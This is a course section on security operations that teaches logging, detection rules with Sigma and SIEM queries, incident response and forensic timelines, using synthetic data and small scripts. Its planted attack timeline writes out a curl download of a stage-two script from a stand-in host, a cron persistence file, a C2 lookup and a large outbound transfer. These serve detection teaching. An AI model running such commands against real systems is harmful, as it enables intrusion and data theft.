This is the section where the course turns from building defences to running them. It assumes the earlier security sections: you know the CIA triad, how authentication and authorisation work, what the common web and cloud weaknesses are, and how a network is put together. Here you learn what a security team does every day: collect logs, turn them into alerts, respond when an alert is real, keep systems patched, learn from other people's breaches, and test its own defences the way an attacker would, but legally and with permission. You do not need to be an analyst to benefit. A data engineer who can reason about logs, pipelines and alert quality is very useful to a security team, and the reverse is also true.

**What you will be able to do afterwards**

- Decide what to log, where it should go, how long to keep it, and why every timestamp must be in UTC.
- Explain how a raw log line becomes an alert, write a detection rule (in Sigma form and as a query), and measure its noise with precision and alert-fatigue arithmetic.
- Run an incident with the NIST lifecycle, severity levels, roles and a timeline, and write a blameless review.
- Preserve evidence correctly (hash first, work on a copy), build a timeline, and prioritise vulnerabilities with more than a CVSS score.
- Use indicators of compromise (IOCs) sensibly and read a public breach report critically.
- Describe how penetration tests are scoped and reported, why memory-unsafe code is exploitable and how memory-safe languages help, and how red, blue and purple team exercises improve detection.
- Follow a free learning ladder (wargames, CTFs, labs), start bug bounty work safely, and plan 12 months of certifications and portfolio work.

**The big picture.** Security operations is a loop with five beats. **Collect** events from every layer you built in the earlier sections (hosts, network, identity, cloud, applications). **Detect** by running rules and models over them, which produces alerts. **Respond** to the alerts that matter: contain, remove the attacker, recover. **Learn** from each incident, each public breach and each test, and feed the lessons back as new rules, patches and habits. **Test** yourself before a real attacker does, through scans, penetration tests and purple team exercises. Almost everything in this section is one of those five beats, and almost every failure in real security teams is a broken link between two of them: logs that were never collected, alerts nobody reads, incidents nobody reviews.

Each topic follows the usual order: plain words, explanation, Go deeper, Check yourself, and resources to learn more.

> **Tip:** Every program in this section runs on a laptop with plain Python 3 and no installs. The log data is synthetic: a script that I wrote generates it, using only the reserved documentation address ranges, with a planted attack story so you can check your detections against the truth. SIEM products, EDR agents, Sigma and YARA tooling, Splunk and Elastic are not installed here, so their queries and rules appear as text marked "not run". No script in this section touches a real network or a real system.

## Detect and respond

A defender can only see what was recorded. The first topic is therefore about recording well: what to collect, where to send it, and how to keep it trustworthy. The second turns those records into alerts, which is where detection engineering begins and where most teams drown in noise. The third covers what happens when an alert turns out to be real, and the fourth what evidence you keep while it happens.

The last two topics of the group look outwards and forwards. Vulnerability management finds weaknesses before an attacker does and decides which to fix first. Threat intelligence feeds you what others have learnt the hard way. All six share one habit: write down what you saw and when, in a form that another person (or a script) can read later.

[[fig:secops_pipeline]]

### Logging and monitoring: what to collect and where it goes

::: plain
Think of a shop that has a till receipt for every sale, a camera over the door and a visitors' book at the back. When money goes missing, those records are the only way to find out what happened, and they only help if they are complete, in order, and kept somewhere the thief cannot reach. Security logging is the same. Every system writes down what it did, a collector gathers those notes in one safe place, and the clocks must agree so the story can be put in order.
:::

**What is worth collecting.** Start from questions you will need to answer after an incident: who logged in, from where, and did it work? What did they change? What ran on this machine? Which hosts talked to which addresses? Which data was read? That gives a short list of log sources:

| Source | What it answers | Examples |
|---|---|---|
| Authentication and identity | Who signed in, failures, MFA, role changes | Linux `auth.log`, identity provider logs, cloud sign-in logs |
| Administrative actions | Who changed configuration or permissions | Google Cloud Admin Activity audit logs, Kubernetes audit log |
| Process and host activity | What programs ran, what files changed | Linux `auditd`, EDR (endpoint detection and response) telemetry |
| Network | Who talked to whom, DNS lookups | VPC flow logs, firewall logs, DNS query logs |
| Application | Business events and errors | Structured JSON from your own services |
| Data access | Who read sensitive tables or objects | BigQuery data access audit logs, database audit logs |

In Google Cloud, Admin Activity audit logs are written by default and cannot be turned off, but Data Access audit logs are off by default for most services (BigQuery is the exception), so enabling them for sensitive data is a decision you make on purpose.

**Structured logs beat free text.** A log line such as `Failed password for admin from 203.0.113.50` needs a regular expression to read. A JSON event with named fields needs none. Python's standard `logging` module can do this with a small formatter (run on the Mac; the timestamp is the time of the run):

```python
class JsonFormatter(logging.Formatter):
    def format(self, r):
        d = {"ts": datetime.fromtimestamp(r.created, timezone.utc).isoformat(timespec="milliseconds"),
             "level": r.levelname, "service": "orders-api", "event": r.getMessage(), **getattr(r, "ctx", {})}
        return json.dumps(d)
# log.info("login_failed", extra={"ctx": {"user": "asha", "src_ip": "192.0.2.10", "request_id": "r-123"}})
# Output:
# {"ts": "2027-01-01T19:28:36.560+00:00", "level": "INFO", "service": "orders-api", "event": "login_failed", "user": "asha", "src_ip": "192.0.2.10", "request_id": "r-123"}
```

**Where logs go.** A typical path is: the source writes a log; an **agent** on the host (Fluent Bit, Vector, Filebeat, the Google Cloud Ops Agent) reads it and ships it; a **queue** (Kafka or Pub/Sub, which you already know) absorbs bursts; a **processor** parses, normalises and enriches; and a **store** keeps it: a SIEM for detection, a data lake or BigQuery for cheap long-term search. Because the queue may deliver an event twice, give every event an id so that downstream jobs can deduplicate.

**Normalise and fix time.** Different sources write different formats, and different time zones. The toy below (`normalise.py`, run on the Mac) parses three real-world shapes, a syslog line, an nginx access line and a JSON event, into one schema with UTC timestamps, and corrects one host whose clock I declared to be 7 minutes fast:

```python
SKEW = {"bastion-1": timedelta(minutes=7)}     # this host's clock runs 7 minutes fast (measured against NTP)
# syslog carries no zone or year: the parser must be told both
ts = datetime.strptime(f"2026 {mon} {day} {hms}", "%Y %b %d %H:%M:%S").replace(tzinfo=LOCAL)
ts = ts.astimezone(timezone.utc) - SKEW.get(host, timedelta())
# Output:
# auth  {"ts": "2026-01-02T05:01:05+00:00", "host": "bastion-1", "program": "sshd", "message": "Failed password for admin from 203.0.113.50 port 50122 ssh2"}
# nginx {"ts": "2026-01-02T05:01:09+00:00", "src_ip": "198.51.100.7", "method": "GET", "path": "/api/orders", "status": 200}
# app   {"ts": "2026-01-02T05:01:12+00:00", "level": "WARN", "message": "login rejected", "user": "admin"}
```

The three events now sort into one order, four and three seconds apart. Without the conversion, one would appear at 10:38 and the others at 05:01 or 10:31 depending on their zone. Run NTP (Network Time Protocol) on every host, log in UTC, and use the RFC 3339 format (`2026-01-02T05:01:05Z`). On the Docker VM I checked `timedatectl`, which reports `System clock synchronized: yes` and `NTP service: active`: that is what you want to see everywhere.

**Retention and cost.** Decide how long each source is kept and at which tier. The same script prints the arithmetic for an illustrative 200 GB per day:

```text
200 GB/day x 30 days hot   = 6.0 TB searchable
200 GB/day x 365 days total = 73.0 TB; cold tier holds 67.0 TB
after 5:1 compression the cold tier is about 13.4 TB
```

Rules set a floor: payment-card and other compliance standards (PCI DSS is the usual example) require audit logs to be kept for a defined period, with the recent part immediately searchable. Privacy law sets a ceiling on keeping personal data. I did not re-check the exact periods for this guide, so read the current text of the standard that applies to you; this is not legal advice.

**What not to log.** Never write passwords, session tokens, API keys, full card numbers or health data into logs. Logs are copied to many systems and read by many people, so a secret in a log is a secret leaked. Log the last four digits, a hash, or an id instead.

> **Pitfall:** Logging on the same host as the attacker. Someone who gets root can delete the local log. Ship logs off the machine quickly, to a store that the host's own credentials can append to but not erase.

> **Tip:** For Linux hosts, `auditd` can record changes to sensitive paths. This rule (not run here; `auditd` is not installed on the Mac or in the test container) watches the cron directory for writes and attribute changes and tags them for search: `-w /etc/cron.d/ -p wa -k cron_change`.

::: deeper
**Syslog and formats.** Classic syslog (RFC 5424) has a priority, a version, an RFC 3339 timestamp, hostname, application, process id and message id. Older BSD-style lines, like the `Jan  2 10:38:05` one above, have no year and no zone, which is why parsers must be told. Newer schemas such as Elastic Common Schema (ECS) and the Open Cybersecurity Schema Framework (OCSF) name the fields (`source.ip`, `user.name`) so rules written for one product work on logs from another.

**Log injection.** If an application writes user input into a log line unescaped, an attacker can include a newline and a fake line such as a successful login. Use structured logging (the JSON encoder escapes newlines) and treat log text as untrusted when you display it.

**Integrity.** For evidence-grade logs, write to write-once storage, restrict who can delete, and optionally chain hashes so that removing a line is detectable. Separate the account that writes logs from the one that administers them.

**Clock problems.** Virtual machines pause and resume, containers share the host clock, and laptops sleep. A host 7 minutes off makes an attack chain look impossible. Monitor clock offset as a log source of its own.

> **Interview:** "What would you log for a login service?" Successes and failures with user id, source address, user agent, method (password, MFA type) and result; password resets and MFA changes; lockouts; administrative role changes. Not the password or the token. Each event carries a UTC timestamp, a request id and the service name, and is shipped off the host.

> **Interview:** "Why use UTC everywhere?" Because correlating events across hosts and regions needs one reference, and local time has daylight saving jumps and missing zone information. Convert to local time only when displaying.
:::

::: check
?? Name four log sources a security team needs and one question each answers.
Authentication logs (who signed in and who failed), cloud admin audit logs (who changed permissions or configuration), process or EDR telemetry (what ran on a host), and DNS or flow logs (which hosts contacted which names and addresses). Application logs add business context.

?? Why ship logs off the host quickly?
An attacker with control of the host can edit or delete local logs. A copy already stored elsewhere, which the host cannot erase, preserves the evidence.

?? A syslog line says `Jan  2 10:38:05` and a JSON event says `2026-01-02T10:31:12+05:30`. What must you know before merging them?
The syslog line has no year or time zone, so you need to know the host's zone (and whether its clock is accurate). Convert both to UTC before sorting.
:::

::: resources
- Article: [CISA: Best practices for event logging and threat detection](https://www.cisa.gov/resources-tools/resources/best-practices-event-logging-and-threat-detection) · government guidance on what to log and how to keep it
- Docs: [NIST SP 800-92: Guide to Computer Security Log Management](https://csrc.nist.gov/pubs/sp/800/92/final) · the classic reference on collection, storage and analysis
- Article: [OWASP Logging Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html) · what application logs should and should not contain
- Docs: [Cloud Audit Logs overview](https://cloud.google.com/logging/docs/audit) · Admin Activity, Data Access and the other log types
- Spec: [RFC 5424: The Syslog Protocol](https://www.rfc-editor.org/rfc/rfc5424) · the structured format and its fields
- Video: [Mastering AuditD: Efficient Logging and Rule Management](https://www.youtube.com/watch?v=wbwqoQIj_bE) · Red Hat on Linux audit rules and searching
- Docs: [auditctl(8)](https://man7.org/linux/man-pages/man8/auditctl.8.html) · every rule option, including watches
:::

### SIEM, detection engineering and Sigma rules

::: plain
A SIEM (security information and event management) system is a very patient security guard who reads every log line all day. You give it rules such as "ten failed logins from one address in a minute" and it raises a flag each time one matches. **Detection engineering** is the craft of writing those rules so the guard flags real trouble and does not cry wolf hundreds of times a day, because a guard who cries wolf gets ignored.
:::

**From a log line to an alert.** A SIEM (Splunk, Elastic Security, Microsoft Sentinel, Google Security Operations and others) does four things: it ingests and indexes logs, it normalises fields, it runs **detection rules** on a schedule or on the stream, and it manages the resulting **alerts** (assignment, status, notes, links to cases). Rules come in a few shapes:

| Shape | Example | Weakness |
|---|---|---|
| Single event match | A file is written under `/etc/cron.d/` | Noisy if the event is common |
| Threshold | 10 failed logins from one address in 60 seconds | Needs a sensible window and grouping |
| Sequence or correlation | Successful login after many failures from the same address | Needs state and joins |
| Baseline or anomaly | A host sends ten times its usual bytes out | Needs a baseline; can be opaque |
| Indicator match | A destination address is on a threat feed | Only as good as the feed |

**A rule engine you can read.** The toy below (`detect.py`, run on the Mac) is a 50-line version of what a SIEM does. Events are JSON lines: 1,576 synthetic events over one hour, of which 46 are a planted attack (the script knows which, a real SIEM does not). A rule is plain data; here is the engine's core and two rule sets:

```python
def run_rule(rule, events):
    kind = rule["type"]
    hits = [e for e in events if match(e, rule["selection"])]
    if kind == "match":
        return [(e["ts"], rule["name"], e) for e in hits]
    if kind == "threshold":                      # >= count hits per group key within window seconds
        ...  # keep a sliding window per group; alert once per window when len(window) >= count

NAIVE = [
 {"name": "any failed login x3 in 5 min", "type": "threshold", "selection": {"event": "ssh_login_failed"}, "group_by": "src_ip", "window": 300, "count": 3},
 {"name": "curl was run", "type": "match", "selection": {"event": "process_start", "image": "curl"}},
 {"name": "file written", "type": "match", "selection": {"event": "file_write"}},
]
TUNED = [
 {"name": "ssh brute force (10 fails/60s)", "type": "threshold", "selection": {"event": "ssh_login_failed"}, "group_by": "src_ip", "window": 60, "count": 10},
 {"name": "curl over plain http", "type": "match", "selection": {"event": "process_start", "image": "curl", "cmdline|contains": "http://"}},
 {"name": "cron file written", "type": "match", "selection": {"event": "file_write", "path|startswith": "/etc/cron"}},
 {"name": "huge outbound transfer", "type": "match", "selection": {"event": "outbound_bytes", "bytes|gt": 500_000_000}},
]
```

The listing is an excerpt (the `...` stands for the sliding-window code). Running both sets against the same hour of data prints:

```text
== NAIVE rule set ==
any failed login x3 in 5 min       alerts=  4  true=  1  false=  3
curl was run                       alerts= 75  true=  1  false= 74
file written                       alerts=  1  true=  1  false=  0
total alerts=80, false positives=77, precision=0.04

== TUNED rule set ==
ssh brute force (10 fails/60s)     alerts=  2  true=  2  false=  0
curl over plain http               alerts=  1  true=  1  false=  0
cron file written                  alerts=  1  true=  1  false=  0
huge outbound transfer             alerts=  1  true=  1  false=  0
total alerts=5, false positives=0, precision=1.00
```

Eighty alerts with 4% precision became five alerts with no false positives, with three changes: a higher threshold over a shorter window, a narrower condition (`curl` is normal, `curl` fetching a plain `http://` script is not), and a path prefix instead of "any file". The 74 false `curl` alerts include a nightly backup job that I planted on purpose: every real environment has one. The tuned set is still **not complete**: it misses the login that succeeded after the brute force and the DNS lookup. A third rule, a sequence rule in `sequence.py`, closes the first gap:

```text
ALERT success after 40 failures: user=deploy src=203.0.113.50 host=bastion-1 t=1767313335
```

**Sigma: write the rule once.** Sigma is an open, vendor-neutral format for detection rules: a YAML file with a `logsource` (which logs), a `detection` (selections and a `condition`), and metadata (`level`, `falsepositives`, ATT&CK `tags`). Converters (pySigma and its backends for Splunk, Elastic and others) translate it to each product's query language. A single-event Sigma rule for the failed login (not run here: the Sigma tooling is not installed, and field names depend on your pipeline):

```yaml
title: SSH failed login
name: ssh_failed_login
status: experimental
logsource:
  product: linux
  service: auth
detection:
  selection:
    event_type: ssh_login_failed
  condition: selection
falsepositives:
  - Users mistyping passwords
level: low
tags:
  - attack.credential-access
  - attack.t1110
```

A plain Sigma rule has no "ten times in a minute". That is a **correlation rule**, a separate Sigma meta-rule type that refers to the base rule (not run; backend support varies, so check yours):

```yaml
title: SSH brute force (10 failures in 60 seconds per source)
correlation:
  type: event_count
  rules:
    - ssh_failed_login
  group-by:
    - src_ip
  timespan: 60s
  condition:
    gte: 10
```

The same idea in two product languages (not run; I have neither Splunk nor Elastic here):

```text
index=auth event=ssh_login_failed earliest=-1h
| bin _time span=60s
| stats count by _time, src_ip
| where count >= 10

FROM logs-auth-*
| WHERE event.action == "ssh_login_failed"
| STATS failures = COUNT(*) BY src_ip = source.ip, minute = BUCKET(@timestamp, 1 minute)
| WHERE failures >= 10
```

**Alert fatigue is arithmetic.** If an analyst needs about eight minutes per alert and three analysts each spend 60% of an eight-hour shift on triage, they can close about 108 alerts a day. The script `fatigue.py` (run) shows what happens at 600 alerts a day:

```text
capacity  : 108 alerts/day at 8 min each
arrival   : 600 alerts/day -> backlog grows by 492 per day
precision   2%:  12.0 real alerts/day hidden among 600; chance a random alert is real = 2%
precision  10%:  60.0 real alerts/day hidden among 600; chance a random alert is real = 10%
precision  50%: 300.0 real alerts/day hidden among 600; chance a random alert is real = 50%
after removing 70% of volume: 180/day vs capacity 108 -> backlog 72
```

The numbers are illustrative, but the lesson is real: volume you cannot triage is the same as no detection. Tune by narrowing conditions, allow-listing known jobs (with an expiry date and an owner), raising thresholds, enriching alerts with context, and retiring rules nobody acts on.

> **Pitfall:** Measuring a rule only by whether it fires on the attack. A rule that fires on the attack and on 74 harmless events is not a good rule. Always test against a day of normal data as well (precision) and against the attack (recall).

> **Tip:** Keep rules in version control, review them like code, give each a test (a sample log that must fire it and one that must not), and record the ATT&CK technique. That is **detection as code**.

::: deeper
**Precision and recall.** Precision is the share of alerts that are real; recall is the share of real attacks that alert. Tuning for one usually costs the other. Rules for rare, high-impact behaviour (a new cron file on a bastion) can accept low precision; rules for common behaviour need high precision.

**Detection strategy.** Palantir's Alerting and Detection Strategy framework asks for a goal, the ATT&CK categorisation, a strategy abstract, technical context, blind spots and assumptions, false positives, a validation method and a response note for every rule. Writing blind spots down is the part that matters: it tells the next engineer what the rule does not see.

**Pyramid of pain.** Rules keyed on hashes and addresses are easy for an attacker to dodge; rules keyed on behaviour (a scripting process spawned by a web server) cost the attacker more to evade. Prefer behaviour when you can afford the noise.

**Stream versus scheduled.** Streaming rules alert in seconds but hold state in memory; scheduled queries are simpler and cheaper but alert minutes later. Late-arriving events (a collector was down) can make scheduled rules miss: use a look-back longer than the schedule.

> **Interview:** "How would you reduce false positives on a noisy rule?" Measure first: find what the false hits have in common (a service account, a backup job, a scanner). Then narrow the condition or add a documented exclusion with an owner and expiry; raise thresholds or windows; add enrichment (asset criticality, user role); and only then consider downgrading severity. Re-test against the attack so tuning did not blind the rule.

> **Interview:** "What is Sigma and why use it?" A generic YAML rule format that converters translate into Splunk, Elastic and other queries. It makes detection content shareable and vendor-neutral and lets you move between SIEMs without rewriting rules.
:::

::: check
?? What is the difference between a threshold rule and a sequence rule?
A threshold rule counts matching events per group within a window. A sequence (correlation) rule requires different events in order, such as a successful login after many failures from the same address.

?? In the demo, why did "curl was run" produce 75 alerts and only one was real?
Running `curl` is a normal administrative action, and a nightly backup job alone runs it 30 times. The rule selected a common tool, not an attacker behaviour. Adding the plain `http://` condition selects the suspicious download.

?? Why does Sigma need a correlation rule for "10 failures in a minute"?
A plain Sigma detection matches single events. Counting over time needs state, so the specification defines correlation rules that reference base rules and add a timespan, grouping and a condition.
:::

::: resources
- Docs: [Sigma rules (SigmaHQ documentation)](https://sigmahq.io/docs/basics/rules.html) · the rule format field by field
- Docs: [Sigma correlations](https://sigmahq.io/docs/meta/correlations.html) · event count, value count and temporal rules
- Repo: [SigmaHQ/sigma](https://github.com/SigmaHQ/sigma) · thousands of community rules to read and learn from
- Repo: [Elastic detection rules](https://github.com/elastic/detection-rules) · a public rule set with ATT&CK mappings
- Video: [What Is SIEM? (IBM Technology)](https://www.youtube.com/watch?v=9RfsRn7m7OE) · a short whiteboard overview
- Video: [SOC Alert Tuning and False Positive Reduction (SANS Cyber Defense)](https://www.youtube.com/watch?v=wZBXJGf8OuY) · tuning habits from a training body
- Blog: [Alerting and Detection Strategy Framework (Palantir)](https://medium.com/palantir/alerting-and-detection-strategy-framework-52dc33722df2) · how to document a rule so it can be maintained
:::

### Incident response: the lifecycle, runbooks and communication

::: plain
When a kitchen catches fire, nobody should be deciding who calls the fire brigade. The drill says: one person is in charge, someone calls for help, someone keeps everyone else informed, and afterwards the team asks how the fire started. An incident response plan is that drill for a security incident. It is written in calm conditions so that people under stress only have to follow it.
:::

**What counts as an incident.** An **event** is anything observable (a failed login). An **incident** is an event, or a set of events, that threatens the confidentiality, integrity or availability of your systems or data and needs a coordinated response. Most alerts are events; a few become incidents.

**The lifecycle.** For years the reference was NIST SP 800-61 Revision 2 (2012), with four phases: **Preparation**; **Detection and analysis**; **Containment, eradication and recovery**; **Post-incident activity**. NIST published Revision 3 in April 2025 (the older revision was withdrawn on 3 April 2025). Revision 3 is titled "Incident Response Recommendations and Considerations for Cybersecurity Risk Management: A CSF 2.0 Community Profile" and maps incident response onto the functions of the NIST Cybersecurity Framework 2.0 (Govern, Identify, Protect, Detect, Respond, Recover) instead of a separate four-phase cycle. I checked both statuses on the NIST pages. The four-phase picture is still the way most teams and interviewers explain it, and the content carries over, so learn the phases and know that Revision 3 reframes them as part of overall risk management.

[[fig:secops_ir]]

**Severity levels.** A severity scale decides who is woken up and how fast. A typical, organisation-specific example:

| Level | Meaning | Example | Response |
|---|---|---|---|
| SEV1 | Confirmed compromise of critical systems or data, or active attack | Attacker on the bastion host, data leaving | Page incident commander now; updates every 30 minutes |
| SEV2 | Probable compromise or serious exposure, contained scope | Leaked key found in a public repository | Respond within the hour; updates every 2 hours |
| SEV3 | Suspicious activity, no impact shown | Brute force blocked by lockout | Business hours |
| SEV4 | Informational | Scan noise | Log and review |

**Roles.** Borrowing from the Google SRE approach to incident management: an **incident commander** (IC) who decides and delegates, does not type commands, and keeps the whole picture; **operations or technical leads** who investigate and contain; a **communications lead** who writes updates for management, legal and customers; and a **scribe** who records a timeline as it happens. One shared channel, one shared document, UTC timestamps, and explicit hand-overs. Keep "what we know" separate from "what we think".

**Runbooks.** A runbook (or playbook) is a checklist for a known kind of incident: leaked credential, compromised host, phishing, ransomware, data exposure. It names the trigger, the first checks, the containment choices (disable the account, isolate the host, revoke the key), who must be told and what evidence to keep. The toy `incident.py` (run) encodes a runbook as data and checks an incident record against it. The record below is invented; it follows the attack story from the last topic:

```python
RUNBOOK = {"SEV1": {"declare_min": 15, "update_min": 30, "roles": ["incident_commander", "comms_lead", "scribe"],
                    "steps": ["contain", "eradicate", "recover", "post_incident_review"]}}
# Output:
# metrics:
#   time to detect : 0:00:27
#   time to declare: 0:27:33
#   time to contain: 0:49:33
#   time to recover: 3:09:33
# runbook check for INC-0042 SEV1
#   - declared 28 min after detection (limit 15)
#   - no comms_lead assigned
#   - step not done: post_incident_review
#   - update gap 55 min between 00:55 and 01:50 (limit 30)
#   - update gap 105 min between 01:50 and 03:35 (limit 30)
```

The checker is a few lines of date arithmetic, but the habit matters: define the expected behaviour, measure the real timeline, and review the difference. The metrics are the usual ones: time to detect (from the first malicious event), time to declare, time to contain, time to recover.

**Containment choices.** Short-term containment stops the bleeding (disable the account, block the address, isolate the host from the network while keeping it powered on so memory survives). Eradication removes the cause (the persistence, the vulnerability, the stolen credentials: rotate them all). Recovery restores service from known-good sources and watches closely. Do not reimage a host before you have preserved evidence (next topic).

**Communication.** Tell the right people the right amount at a regular rhythm. Internal updates: what is known, what is being done, what is needed, when the next update comes. Legal and privacy teams decide about external notices: under the GDPR, a personal data breach must be reported to the supervisory authority without undue delay and, where feasible, within 72 hours of becoming aware (Article 33), and other laws and contracts have their own clocks. Never speculate about the cause in a broad channel.

**After the incident.** Hold a **blameless post-incident review** within days: timeline, what went well, what did not, contributing factors, and a short list of owned, dated actions. Blameless does not mean consequence-free; it means you look for weak systems and missing checks rather than a person to blame.

> **Pitfall:** Fixing first and recording later. Without a timeline you cannot tell whether the attacker was in for 30 minutes or 30 days, and you may remove evidence. Assign the scribe before the first command.

> **Tip:** Run a **tabletop exercise** twice a year: the team talks through a scenario (a leaked cloud key, ransomware on a file server) with injects every few minutes. It finds missing phone numbers and unclear authority at the cost of an afternoon.

::: deeper
**Revision 2 versus Revision 3 in practice.** Revision 3 treats incident response as a risk-management activity spread across the CSF functions: preparation is mostly Govern, Identify and Protect; detection and analysis is Detect; the rest is Respond and Recover, with lessons feeding back into all the others. If an interviewer says "the NIST IR lifecycle", answer with the four phases, then add that the 2025 revision maps them to CSF 2.0.

**Containment versus evidence.** Isolating a host by network rule preserves memory and running processes; powering it off destroys them. Cloud equivalents: snapshot the disk, tag the instance, swap its security group to a quarantine group, revoke the instance's role sessions.

**Credentials.** Assume any secret that the compromised system could read is compromised. List them, rotate in a sensible order (the ones that grant most access first), and check the logs for their use before and after rotation.

**Metrics with care.** Mean time to detect and respond are easy to game (declare late, close early). Track them next to evidence of quality: how many incidents had a complete timeline and completed actions.

> **Interview:** "Walk me through how you would handle a suspected compromised server." Confirm the alert and scope it (what else did that account and host touch?); declare an incident at the right severity and assign roles; contain by isolating the host and disabling exposed credentials without powering off; preserve evidence (memory, disk snapshot, logs, with hashes); investigate the timeline; eradicate the cause and rotate secrets; recover from known-good builds and monitor; then write a blameless review with actions.

> **Interview:** "What is the difference between an event and an incident?" An event is any observable occurrence; an incident is an event or set of events that actually or potentially harms security and needs a coordinated response.
:::

::: check
?? Name the four phases of the NIST SP 800-61 Revision 2 lifecycle.
Preparation; detection and analysis; containment, eradication and recovery; post-incident activity.

?? Why should the incident commander not be the person typing commands?
The commander must keep the whole picture, make decisions and handle communication. Someone deep in a terminal loses that view, and work stalls when the only decision-maker is busy.

?? What does a blameless review produce?
A timeline, contributing factors (weak systems, missing checks, unclear process) and a short list of owned, dated actions. It avoids naming a person as the cause so people report problems honestly.
:::

::: resources
- Docs: [NIST SP 800-61 Rev. 3](https://csrc.nist.gov/pubs/sp/800/61/r3/final) · the April 2025 revision, mapped to CSF 2.0
- Article: [Google SRE book: Managing incidents](https://sre.google/sre-book/managing-incidents/) · roles, a single command structure and hand-over habits
- Article: [Google SRE book: Postmortem culture](https://sre.google/sre-book/postmortem-culture/) · how to make reviews blameless and useful
- Docs: [PagerDuty incident response documentation](https://response.pagerduty.com/) · an open, detailed process used in industry
- Article: [Atlassian incident management handbook](https://www.atlassian.com/incident-management/handbook) · severity levels, roles and communication templates
- Docs: [CISA tabletop exercise packages](https://www.cisa.gov/resources-tools/services/cisa-tabletop-exercise-packages) · ready-made scenarios to run with your team
- Video: [Incident Response Explained: NIST 800-61 Rev 3 and the 6 Phases (Taistek)](https://www.youtube.com/watch?v=7p4miRgFvog) · an overview; compare it with the NIST page
:::

### Digital forensics basics: evidence, memory and disk, timelines

::: plain
After a burglary, police put tape around the room and photograph everything before touching anything, because the scene is evidence and can only be disturbed once. Digital forensics follows the same rule. Before you investigate a machine, you take an exact copy, prove by a fingerprint (a hash) that the copy matches the original, and then work only on the copy, so you can always show that you did not change what you found.
:::

**The goals.** Find out what happened, how the attacker got in, what they touched and whether they are still there, and do it in a way that would stand up if the matter reached lawyers, regulators or a court. You do not need to be a forensic specialist to do the first steps correctly; you do need to know what not to do.

**Order of volatility.** Evidence disappears at different speeds. RFC 3227 (Guidelines for Evidence Collection and Archiving) lists what to collect first, from most to least volatile: CPU registers and cache; routing tables, ARP cache, process table, kernel statistics and memory; temporary file systems; disk; remote logging and monitoring data; physical configuration and network topology; archival media. In practice: capture **memory** and volatile state before powering anything off, then take **disk** images, then gather **logs** from elsewhere.

**Preserve, hash, copy.** The steps, run below on a small file standing in for a disk image (the hash values change on each run because the file is random; `forensic.sh`, run on the Mac):

```bash
head -c 1048576 /dev/urandom > disk.img                      # stands in for a disk image taken with a write blocker
printf 'password=hunter2\nhost=db.internal.example\n' | dd of=disk.img bs=1 seek=4096 conv=notrunc 2>/dev/null
shasum -a 256 disk.img | tee disk.img.sha256                  # hash first, record it in the notes
chmod a-w disk.img                                            # original is now read-only
cp disk.img working.img && chmod u+w working.img              # analyse a writable copy, never the original
shasum -a 256 -c disk.img.sha256                              # prove the original is unchanged
printf 'X' | dd of=working.img bs=1 seek=100 conv=notrunc 2>/dev/null   # a careless write to the copy
shasum -a 256 working.img
shasum -a 256 -c disk.img.sha256
strings -n 8 working.img | grep -E 'password|host='
# Output:
# 47c9790694cd131ada5644a0d164ef03af6a78b5cc03bc8d73deff4a853d92d4  disk.img
# disk.img: OK
# a77558c7259c4dbbf505c4f25ddcbb9388abce1666c1428f021d105541d9477e  working.img
# disk.img: OK
# password=hunter2
# host=db.internal.example
```

Read it line by line. The first hash is recorded straight away. The original becomes read-only. The copy is writable, and after I damaged one byte of the copy on purpose its hash changed (`a775...` instead of `47c9...`), while the original still verified with `disk.img: OK`. That is the whole point of hashing: a change to even one byte gives a different SHA-256, so you can prove which file is pristine. The last command shows `strings`, the simplest triage tool: it prints runs of readable text from any binary blob, which is how forgotten secrets and command lines are found in images and memory dumps. (The password is a made-up example written by the script.)

In real work, the image comes from a hardware write blocker or from `dd`, `dc3dd` or `ewfacquire` on a host that is mounted read-only, and the hash and the time are written in a **chain of custody** log: who collected it, when, from what, where it is stored, and every hand-over.

**Memory forensics.** A memory image shows what was running, including processes that never touched the disk, network connections, loaded modules and keys. Acquisition tools differ by operating system (LiME or AVML on Linux, WinPmem on Windows); analysis is usually done with Volatility 3, for instance `vol -f memory.raw windows.pslist` to list processes (not run: none of these tools is installed here, and I have no memory image). In a cloud VM, take a disk snapshot and, if your tooling supports it, a memory capture before stopping the instance.

**Timelines.** The most useful forensic product is an ordered list of events from many sources. Files carry modified, accessed, changed and created times; logs carry event times; browsers and shells keep histories. Merge them in UTC. The example below sets three timestamps on purpose and lists them in order with the file system's own `stat` (macOS syntax, UTC):

```text
2026-01-02T00:22:00Z t/a.sh
2026-01-02T00:23:00Z notes.txt
2026-01-02T00:24:00Z t/b.txt
```

At scale, tools such as Plaso (`log2timeline`) build super-timelines from disks; the scripted version in this course is `timeline.py` (run), which starts from the first alert in the synthetic data and pivots: first the attacker's address, then what the compromised account did within four minutes of logging in, then the address that a command contacted:

```text
first alert: ssh brute force (10 fails/60s) at 00:20:27 UTC

00:20:00  +   0s  40 failed ssh logins from 203.0.113.50 (first of 40, last at 00:21:57)
00:22:15  + 135s  ssh login OK as deploy on bastion-1 from 203.0.113.50
00:22:30  + 150s  process_start: whoami
00:22:42  + 162s  process_start: curl http://198.51.100.99/stage2.sh -o /tmp/s.sh
00:23:00  + 180s  file_write: /etc/cron.d/updater
00:24:21  + 261s  process_start: bash -c 'ls'
00:25:00  + 300s  dns_query c2.bad-domain.example from 10.0.0.12 (same host as the transfer)
00:25:10  + 310s  outbound_bytes 912 MB from 10.0.0.12 to 198.51.100.99
```

Look at `bash -c 'ls'` at 00:24:21. The same account ran it within the window, but it is ordinary background activity that my generator also produces everywhere else. Pivots are wide by nature and an analyst has to decide, with evidence, which lines belong to the story. Also note that the DNS query and the transfer come from `10.0.0.12`, a different host from the bastion: the timeline has just shown that the incident is bigger than the first alert suggested, which is exactly the kind of fact forensics exists to surface.

> **Pitfall:** "Just looking around" on the live evidence. Browsing files changes access times, running tools writes to disk and rebooting destroys memory. Decide what to collect, collect it in order of volatility, and leave the original alone.

> **Tip:** Write down every command you run and when. Your notes are part of the evidence, and the scribe in the incident call can reuse them.

::: deeper
**Hash choices.** SHA-256 is the standard for evidence hashes today; MD5 and SHA-1 have known collision attacks, though older tools and feeds still list them (they are fine to look up known files, not to prove integrity against a hostile party). Record two hashes if a tool requires one of the old ones.

**Live response versus imaging.** On a machine you cannot take offline, you collect volatile data with trusted tools from read-only media and record every command. You accept that the act of collecting changes the machine, and you document that.

**File system times.** The four MACB times (modified, accessed, changed, born) behave differently across file systems; attackers can change modified times ("timestomping") but usually not the change time in the file system metadata, so compare them. Journals and logs give a second opinion.

